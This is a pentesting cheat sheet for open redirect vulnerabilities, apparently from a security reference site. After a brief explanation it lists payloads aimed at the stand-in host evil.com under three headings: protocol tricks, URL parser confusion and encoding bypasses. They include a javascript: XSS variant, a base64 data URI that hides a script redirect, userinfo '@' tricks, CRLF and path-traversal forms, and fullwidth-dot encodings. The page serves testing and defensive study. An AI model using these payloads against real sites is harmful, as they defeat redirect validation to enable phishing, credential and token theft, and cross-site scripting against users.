---
title: "Open Redirect Cheat Sheet: URL Payloads and Filter Bypasses"
description: >-
  Open redirect payloads for protocol handling, URL parser confusion, encoded destinations and hostname validation across redirect chains.
icon: arrow-right-from-bracket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Open Redirect

## Open Redirect — Cheat Sheet

{% hint style="info" %}
**What is Open Redirect?**

An open redirect lets user-controlled input choose a destination outside the intended trust boundary. The decisive result is the resolved browser destination, which may differ from a string check performed before decoding or URL parsing.
{% endhint %}

<details open>

<summary>Protocol Tricks</summary>

{% code title="Protocol-relative redirect" overflow="wrap" %}
```text
//evil.com
```
{% endcode %}

{% code title="Direct absolute URL" overflow="wrap" %}
```text
https://evil.com
```
{% endcode %}

{% code title="JavaScript protocol (XSS variant)" overflow="wrap" %}
```text
javascript:alert(document.domain)
```
{% endcode %}

{% code title="Data URI redirect" overflow="wrap" %}
```text
data:text/html;base64,PHNjcmlwdD5sb2NhdGlvbj0naHR0cHM6Ly9ldmlsLmNvbSc8L3NjcmlwdD4=
```
{% endcode %}

{% code title="Backslash protocol-relative" overflow="wrap" %}
```text
\\evil.com
```
{% endcode %}

{% code title="Escaped slashes" overflow="wrap" %}
```text
\/\/evil.com
```
{% endcode %}

</details>

<details open>

<summary>URL Parser Confusion</summary>

{% code title="@ sign — userinfo trick" overflow="wrap" %}
```text
https://trusted.com@evil.com
```
{% endcode %}

{% code title="URL-encoded @ sign" overflow="wrap" %}
```text
https://trusted.com%40evil.com
```
{% endcode %}

{% code title="Fragment bypass" overflow="wrap" %}
```text
https://evil.com#trusted.com
```
{% endcode %}

{% code title="Query string bypass" overflow="wrap" %}
```text
https://evil.com?trusted.com
```
{% endcode %}

{% code title="Subdomain spoof" overflow="wrap" %}
```text
https://trusted.com.evil.com
```
{% endcode %}

{% code title="Domain suffix confusion" overflow="wrap" %}
```text
https://eviltrusted.com
```
{% endcode %}

{% code title="CRLF in path" overflow="wrap" %}
```text
/%0d/evil.com
```
{% endcode %}

{% code title="Path traversal redirect" overflow="wrap" %}
```text
/evil.com/%2f..
```
{% endcode %}

</details>

<details open>

<summary>Encoding Bypass</summary>

{% code title="URL-encoded slashes" overflow="wrap" %}
```text
https:%2f%2fevil.com
```
{% endcode %}

{% code title="Fully URL-encoded" overflow="wrap" %}
```text
%68%74%74%70%73%3a%2f%2f%65%76%69%6c%2e%63%6f%6d
```
{% endcode %}

{% code title="Encoded colon and slashes" overflow="wrap" %}
```text
https%3A%2F%2Fevil.com
```
{% endcode %}

{% code title="Fullwidth dot bypass" overflow="wrap" %}
```text
http://evil.com%E3%80%82
```
{% endcode %}

{% code title="Unicode dot alternative" overflow="wrap" %}
```text
//evil%E3%80%82com
```
{% endcode %}

</details>
